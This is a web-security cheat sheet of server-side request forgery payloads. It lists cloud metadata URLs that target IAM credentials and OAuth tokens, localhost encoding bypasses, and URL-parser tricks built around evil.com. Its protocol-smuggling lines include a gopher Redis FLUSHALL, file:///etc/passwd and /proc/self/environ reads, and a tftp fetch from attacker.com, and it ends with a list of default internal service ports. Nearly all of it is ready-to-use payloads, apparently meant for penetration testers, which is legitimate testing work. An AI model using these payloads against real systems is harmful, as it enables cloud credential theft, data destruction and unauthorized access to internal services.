---
title: "SSRF Cheat Sheet: Cloud Metadata and Internal Service Payloads"
description: >-
  Server-side request forgery payloads for cloud metadata, internal services, alternate protocols, IP encodings and URL parsing weaknesses.
icon: satellite-dish
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# SSRF

## SSRF — Fetch Contexts & Network Reachability

{% hint style="info" %}
**What is SSRF?**

Server-Side Request Forgery (SSRF) allows input to influence a server's outgoing requests. The reachable destinations and impact depend on the request method, allowed schemes, headers, redirect policy, and whether the response is returned. A callback proves a fetch occurred; it does not by itself prove access to internal services.
{% endhint %}

<details open>

<summary>Cloud Metadata</summary>

{% code title="AWS" overflow="wrap" %}
```text
http://169.254.169.254/latest/meta-data/
```
{% endcode %}

{% code title="AWS" overflow="wrap" %}
```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```
{% endcode %}

{% code title="AWS" overflow="wrap" %}
```text
http://169.254.169.254/latest/user-data
```
{% endcode %}

{% code title="AWS" overflow="wrap" %}
```text
http://169.254.169.254/latest/api/token
```
{% endcode %}

{% code title="GCP" overflow="wrap" %}
```text
http://metadata.google.internal/computeMetadata/v1/
```
{% endcode %}

{% code title="GCP" overflow="wrap" %}
```text
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```
{% endcode %}

{% code title="Azure" overflow="wrap" %}
```text
http://169.254.169.254/metadata/instance?api-version=2021-02-01
```
{% endcode %}

{% code title="Azure" overflow="wrap" %}
```text
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
```
{% endcode %}

{% code title="Alibaba" overflow="wrap" %}
```text
http://100.100.100.200/latest/meta-data/
```
{% endcode %}

{% code title="OpenStack" overflow="wrap" %}
```text
http://169.254.169.254/openstack/latest/meta_data.json
```
{% endcode %}

</details>

<details open>

<summary>IP Bypass Techniques</summary>

{% code title="Standard localhost" overflow="wrap" %}
```text
http://127.0.0.1
```
{% endcode %}

{% code title="All interfaces" overflow="wrap" %}
```text
http://0.0.0.0
```
{% endcode %}

{% code title="Shortened zero IP" overflow="wrap" %}
```text
http://0
```
{% endcode %}

{% code title="127.0.0.1 as decimal" overflow="wrap" %}
```text
http://2130706433
```
{% endcode %}

{% code title="127.0.0.1 as hex" overflow="wrap" %}
```text
http://0x7f000001
```
{% endcode %}

{% code title="127.0.0.1 as octal" overflow="wrap" %}
```text
http://0177.0.0.1
```
{% endcode %}

{% code title="IPv6 loopback" overflow="wrap" %}
```text
http://[::1]
```
{% endcode %}

{% code title="IPv6-mapped IPv4" overflow="wrap" %}
```text
http://[::ffff:127.0.0.1]
```
{% endcode %}

{% code title="Shortened IPv4" overflow="wrap" %}
```text
http://127.1
```
{% endcode %}

{% code title="DNS rebinding via nip.io" overflow="wrap" %}
```text
http://127.0.0.1.nip.io
```
{% endcode %}

{% code title="DNS that resolves to 127.0.0.1" overflow="wrap" %}
```text
http://localtest.me
```
{% endcode %}

{% code title="Burp Collaborator DNS rebinding" overflow="wrap" %}
```text
http://spoofed.burpcollaborator.net
```
{% endcode %}

</details>

<details open>

<summary>Protocol Smuggling</summary>

{% code title="Local file read via file:// protocol" overflow="wrap" %}
```text
file:///etc/passwd
```
{% endcode %}

{% code title="Environment variables via file://" overflow="wrap" %}
```text
file:///proc/self/environ
```
{% endcode %}

{% code title="Redis info via DICT protocol" overflow="wrap" %}
```text
dict://127.0.0.1:6379/INFO
```
{% endcode %}

{% code title="Redis command via Gopher" overflow="wrap" %}
```text
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a
```
{% endcode %}

{% code title="SMTP via Gopher" overflow="wrap" %}
```text
gopher://127.0.0.1:25/_HELO%20localhost%0d%0aMAIL%20FROM...
```
{% endcode %}

{% code title="LDAP protocol access" overflow="wrap" %}
```text
ldap://127.0.0.1:389/%0astats%0aquit
```
{% endcode %}

{% code title="TFTP file fetch" overflow="wrap" %}
```text
tftp://attacker.com/file
```
{% endcode %}

</details>

<details open>

<summary>URL Parsing Tricks</summary>

{% code title="@ sign to confuse URL parser" overflow="wrap" %}
```text
http://evil.com@127.0.0.1
```
{% endcode %}

{% code title="Fragment trick" overflow="wrap" %}
```text
http://127.0.0.1#@evil.com
```
{% endcode %}

{% code title="Null byte in URL" overflow="wrap" %}
```text
http://127.0.0.1%00@evil.com
```
{% endcode %}

{% code title="Query string trick" overflow="wrap" %}
```text
http://127.0.0.1?@evil.com
```
{% endcode %}

{% code title="Backslash before @ sign" overflow="wrap" %}
```text
http://evil.com\@127.0.0.1
```
{% endcode %}

{% code title="Fullwidth dot characters" overflow="wrap" %}
```text
http://127。0。0。1
```
{% endcode %}

{% code title="Circled digit characters" overflow="wrap" %}
```text
http://①②⑦.⓪.⓪.①
```
{% endcode %}

</details>

<details open>

<summary>Internal Services</summary>

{% code title="SSH service banner" overflow="wrap" %}
```text
http://127.0.0.1:22
```
{% endcode %}

{% code title="Redis (default port)" overflow="wrap" %}
```text
http://127.0.0.1:6379
```
{% endcode %}

{% code title="Memcached (default port)" overflow="wrap" %}
```text
http://127.0.0.1:11211
```
{% endcode %}

{% code title="MongoDB (default port)" overflow="wrap" %}
```text
http://127.0.0.1:27017
```
{% endcode %}

{% code title="Elasticsearch (default port)" overflow="wrap" %}
```text
http://127.0.0.1:9200
```
{% endcode %}

{% code title="MySQL (default port)" overflow="wrap" %}
```text
http://127.0.0.1:3306
```
{% endcode %}

{% code title="PostgreSQL (default port)" overflow="wrap" %}
```text
http://127.0.0.1:5432
```
{% endcode %}

{% code title="Common internal web server" overflow="wrap" %}
```text
http://127.0.0.1:8080
```
{% endcode %}

{% code title="Consul API (default port)" overflow="wrap" %}
```text
http://127.0.0.1:8500
```
{% endcode %}

{% code title="Docker API (unauth)" overflow="wrap" %}
```text
http://127.0.0.1:2375
```
{% endcode %}

</details>
